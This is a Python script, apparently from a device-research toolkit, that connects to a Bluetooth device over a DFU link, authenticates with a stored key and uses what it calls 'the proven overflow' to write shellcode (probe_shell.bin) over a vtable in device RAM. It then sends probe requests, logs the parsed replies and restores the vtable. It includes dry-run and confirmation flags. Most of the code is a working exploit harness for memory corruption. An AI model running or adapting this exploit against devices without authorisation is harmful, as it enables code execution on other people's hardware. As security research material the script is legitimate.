#!/usr/bin/env python3
"""Read-only probe: what does the fake gate see for 1- vs multi-frame data?

Installs probe_shell.bin through the proven overflow, sends a 9-byte and a
25-byte 'M6Q' request, prints the parsed flags/type/length/data, restores the
vtable.  No flash access, no manual mode.

SPDX-License-Identifier: MIT
"""
from __future__ import annotations

import argparse
import asyncio
import pathlib
import struct
import sys

import live_dump as ld
import g1_write as g1

HERE = pathlib.Path(__file__).parent


async def collect(client, payload, mtu, timeout=6.0):
    client.frames.clear()
    if not await ld.one_shot(client, payload, 0, 0x61, mtu):
        return []
    await asyncio.sleep(0.2)
    bodies = [b for _t, b in ld.messages(list(client.frames))]
    out = [b for b in bodies if b[:4] == b"M6Q1"]
    if not out:
        # wait a little longer for the notification
        body = await ld.wait_for_body(
            client, lambda _t, b: b[:4] == b"M6Q1", timeout)
        if body:
            out = [body]
    return out


async def run(args):
    rep = g1.Report()
    key = bytes.fromhex(ld.KEY_FILE.read_text().strip().removeprefix("0x"))
    client = ld.DfuClient(ld.ADDR, key, mtu=args.mtu, timeout=30.0,
                          auth_mode="new", bluez_path=ld.PATH)
    print(f"connect {ld.ADDR}", flush=True)
    await client.connect()
    mtu = client.mtu
    print(f"mtu in use: {mtu}", flush=True)
    installed = False
    try:
        if args.no_auth:
            print("skip auth (persisted token)", flush=True)
        else:
            await client.authenticate()
        client.frames.clear()
        installed = True
        shell = (HERE / "probe_shell.bin").read_bytes()
        span = ld.build_span(shell, g1.VT_OFF)
        payload = ld.cmd32_payload(ld.COUNT, span)
        print(f"install: shell={len(shell)} span={len(span)}", flush=True)
        if not await ld.one_shot(client, payload, 0, 0x21, mtu):
            rep.check("overflow link survived", False)
            return rep
        await asyncio.sleep(0.9)
        got = ld.messages(list(client.frames))
        rep.check("overflow returned 08 01",
                  any(b[:2] == b"\x08\x01" for _t, b in got))

        for label, n in (("single 9 B", 6), ("multi 25 B", 22),
                         ("multi 40 B", 37)):
            payload = b"M6Q" + bytes(n)
            bodies = await collect(client, payload, mtu)
            rep.check(f"{label}: reply count == 1", len(bodies) == 1,
                      f"{len(bodies)}")
            for b in bodies[:2]:
                flags = b[4]
                typ = b[5]
                length = struct.unpack_from("<H", b, 6)[0]
                print(f"  {label}: type={typ} flags={flags:#04x} "
                      f"len={length} data={b[8:].hex()}", flush=True)
            if bodies:
                b = bodies[0]
                rep.check(f"{label}: parsed len == request len",
                          struct.unpack_from("<H", b, 6)[0] == 3 + n,
                          f"{struct.unpack_from('<H', b, 6)[0]} vs {3 + n}")
    finally:
        if installed:
            await g1.restore(client, mtu, rep)
        await client.disconnect()
        print("disconnected", flush=True)
        rep.save("probe-report")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--execute", action="store_true")
    ap.add_argument("--i-understand-ram-write", action="store_true")
    ap.add_argument("--no-auth", action="store_true")
    ap.add_argument("--mtu", type=int, default=23)
    args = ap.parse_args()
    if not args.execute:
        print("DRY RUN — installs probe_shell, sends M6Q and restores.")
        print("Read-only: no flash access. Flags: --execute --i-understand-ram-write")
        return 0
    if not args.i_understand_ram_write:
        print("refusing without --i-understand-ram-write")
        return 2
    rep = asyncio.run(run(args))
    print(f"\n{'FAIL' if rep.failures else 'PASS'}: "
          f"{len(rep.failures)} problem(s)")
    return 1 if rep.failures else 0


if __name__ == "__main__":
    raise SystemExit(main())
